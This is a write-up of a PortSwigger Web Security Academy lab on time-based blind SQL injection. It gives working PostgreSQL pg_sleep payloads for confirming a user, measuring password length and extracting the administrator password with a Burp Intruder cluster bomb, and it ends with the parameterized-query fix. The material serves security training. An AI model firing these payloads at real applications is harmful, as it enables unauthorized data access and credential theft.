# Blind SQL Injection with Time Delays and Information Retrieval

**Source:** PortSwigger Web Security Academy
**Difficulty:** Practitioner
**Category:** SQL Injection (Blind, Time-Based)

## What this lab is about

Most web apps work synchronously: your request comes in, the app runs the SQL query, waits for the database to return a result, and only then sends the response back. Nothing happens in between.

This matters for exploitation. If you can make the database pause for a few seconds, the app has no choice but to also take that long to respond, since it's just waiting the whole time. That delay becomes your signal, even if the app shows no content, no error, nothing visible at all.

This is the fallback technique used when neither a content difference (Lab 9) nor an error difference (Lab 10) is available.

## The pause function

PostgreSQL's `pg_sleep(seconds)` pauses execution for the given number of seconds. We wrap it in the same `CASE WHEN...THEN...ELSE...END` structure from earlier labs, just swapping the output for a delay instead of a crash or a text value.

## Why `;` instead of `AND`

This lab uses `;` to start a brand new, independent query, unlike earlier labs that used `AND` to attach a condition onto the existing query.

`pg_sleep()` needs to run as its own standalone command, not squeezed into a boolean condition. If it were combined with the tracking ID query using `AND`, the database would need `pg_sleep()` to return true or false to satisfy `AND`'s requirement. But `pg_sleep()` doesn't return a boolean, so the query would throw a type error instead of running.

**Note:** payloads below are shown in plain SQL for readability. When actually sent, special characters like `;` were URL-encoded (`;` became `%3B`) so they'd travel correctly through the cookie header.

## Step 1: confirm the time delay mechanism works

```sql
';select case when (1=1) then pg_sleep(10) else pg_sleep(0) end--
```
Page took 10 seconds to respond, confirming the mechanism works and the app processes queries synchronously.

## Step 2: confirm the username exists

```sql
';select case when (username='administrator') then pg_sleep(10) else pg_sleep(0) end from users--
```
10 second delay, confirming `administrator` exists.

## Step 3: determine the password length

```sql
';select case when (username='administrator' AND length(password)>=20) then pg_sleep(10) else pg_sleep(0) end from users--
```
Tested increasing numbers until the delay stopped appearing. Password length confirmed to be exactly 20 characters.

## Step 4: extract the password character by character

```sql
';select case when (username='administrator' AND substring(password,1,1)='a') then pg_sleep(10) else pg_sleep(0) end from users--
```

This step used Burp Intruder:
- Sent the request to Intruder
- Used a **Cluster Bomb** attack with two payload markers, one on the offset number, one on the character guess
- Payload lists: `1-20` for offset, `a-z` and `0-9` for the character
- Set **Resource Pool → Maximum concurrent requests = 1**, so requests run one at a time and timing readings stay accurate
- Started the attack, and out of all 720 requests, looked for the ones where **Response received** was around 10,000 milliseconds or more

**Password found:** `2ms1hjygxig5jj9euf83`

## Step 5: log in

Logged in as `administrator` using the extracted password. Lab solved.

## How it works

- The app gives zero visible feedback through content or errors, so timing becomes the only usable signal.
- Running requests one at a time matters because overlapping delayed requests can distort individual timing readings, making it harder to trust which specific request actually triggered the delay.

## Why this matters

Even when an app handles errors gracefully and shows no content difference at all, blind SQL injection is still exploitable as long as the query runs synchronously. Timing is the last resort signal, and it works reliably as long as requests are tested one at a time.

## Proof

<details>
<summary>Click to view screenshots</summary>
  
![Confirming the existence of username administrator](./screenshots/lab12-length.png)
![Confirming the password length with a time delay](./screenshots/lab12-length.png)
![Burp Intruder cluster bomb attack with Resource Pool set to 1 concurrent request](./screenshots/lab12-intruder.png)
![Lab solved, logged in as administrator](./screenshots/lab12-solved.png)


</details>

## Fix

Parameterized queries, same fix as every injection lab. There's no way to "disable" time-based detection specifically, the fix has to remove the attacker's ability to inject logic into the query at all.
